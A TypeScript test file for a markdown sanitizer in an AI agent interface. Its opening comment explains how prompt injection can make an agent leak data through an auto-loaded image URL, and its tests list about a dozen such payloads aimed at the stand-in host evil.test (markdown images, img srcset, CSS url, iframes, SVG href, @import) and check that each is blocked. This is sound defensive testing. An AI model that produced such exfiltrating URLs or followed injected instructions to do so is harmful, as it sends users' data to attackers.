import { isSafeResource, renderSanitizedMarkdown } from './markdown-renderer.service'

/**
 * A prompt injection can make an agent write an image whose URL carries the data it read: the browser fetches it the
 * moment the answer is shown, with no click. Nothing rendered may make the browser contact another host on its own.
 */
describe('renderSanitizedMarkdown: no external resource is loaded without a click', () => {
  const render = (markdown: string): HTMLElement => {
    const host = document.createElement('div')
    host.innerHTML = renderSanitizedMarkdown(markdown)
    return host
  }

  it.each([
    ['a markdown image', '![x](https://evil.test/?d=secret)'],
    ['a protocol-relative markdown image', '![x](//evil.test/a.png)'],
    ['an <img src>', '<img src="https://evil.test/a.png">'],
    ['an <img srcset>', '<img srcset="https://evil.test/a.png 1x">'],
    ['a CSS background', '<span style="background:url(https://evil.test/a)">x</span>'],
    ['a <video poster>', '<video poster="https://evil.test/p.png"></video>'],
    ['a <picture><source srcset>', '<picture><source srcset="https://evil.test/a"></picture>'],
    ['an <iframe>', '<iframe src="https://evil.test"></iframe>'],
    ['an SVG <image href>', '<svg><image href="https://evil.test/a"/></svg>'],
    ['an SVG <use xlink:href>', '<svg><use xlink:href="https://evil.test/a#x"/></svg>'],
    ['a <style> import', '<style>@import url(https://evil.test/a.css)</style>'],
    ['a <link> stylesheet', '<link rel="stylesheet" href="https://evil.test/a.css">'],
    ['a <table background>', '<table background="https://evil.test/a.png"><tr><td>x</td></tr></table>'],
  ])('blocks %s', (_label, markdown) => {
    expect(renderSanitizedMarkdown(markdown)).not.toContain('evil.test')
  })

  it('marks a blocked image and keeps its alt text, so the user sees what happened', () => {
    const img = render('![the chart](https://evil.test/c.png)').querySelector('img')
    expect(img?.getAttribute('src')).toBeNull()
    expect(img?.getAttribute('data-blocked')).toBe('external-resource')
    expect(img?.getAttribute('alt')).toBe('the chart')
  })

  it('gives an alt text to a blocked image that had none', () => {
    const img = render('<img src="https://evil.test/a.png">').querySelector('img')
    expect(img?.getAttribute('alt')).toBe('External image blocked')
  })

  it('keeps an image served by Coday (same origin)', () => {
    const img = render('![x](/api/agentos/exchange/x.png)').querySelector('img')
    expect(img?.getAttribute('src')).toBe('/api/agentos/exchange/x.png')
    expect(img?.hasAttribute('data-blocked')).toBe(false)
  })

  it('keeps an absolute URL of the same origin', () => {
    const url = `${window.location.origin}/api/x.png`
    expect(render(`![x](${url})`).querySelector('img')?.getAttribute('src')).toBe(url)
  })

  it('keeps an embedded data image', () => {
    const src = 'data:image/png;base64,iVBORw0KGgo='
    expect(render(`![x](${src})`).querySelector('img')?.getAttribute('src')).toBe(src)
  })

  it('keeps an external link clickable, in a new tab, with its icon', () => {
    const a = render('[lien](https://example.com)').querySelector('a')
    expect(a?.getAttribute('href')).toBe('https://example.com')
    expect(a?.getAttribute('target')).toBe('_blank')
    expect(a?.getAttribute('rel')).toBe('noopener noreferrer')
    expect(a?.querySelector('.external-link-icon')?.textContent).toBe('↗')
  })

  it('keeps the column alignment of a table (an align attribute, not a style)', () => {
    const el = render('| a | b |\n|:-:|--:|\n| 1 | 2 |')
    expect(el.querySelector('.ds-md-table table')).not.toBeNull()
    expect(el.querySelector('th')?.getAttribute('align')).toBe('center')
    expect(el.querySelectorAll('td')[1]?.getAttribute('align')).toBe('right')
  })

  it('keeps a code block and its copy button', () => {
    const el = render('```\ncode\n```')
    expect(el.querySelector('.ds-md-code pre code')?.textContent).toBe('code\n')
    expect(el.querySelector('.ds-md-code__copy')).not.toBeNull()
  })
})

describe('isSafeResource', () => {
  it.each(['/a.png', 'a.png', `${window.location.origin}/a`, 'data:image/png;base64,AA', 'blob:http://localhost/x'])(
    'accepts %s',
    (value) => expect(isSafeResource(value)).toBe(true)
  )

  it.each(['https://evil.test/a', '//evil.test/a', 'data:text/html,<b>x</b>', 'http://localhost:1/a'])(
    'refuses %s',
    (value) => expect(isSafeResource(value)).toBe(false)
  )
})
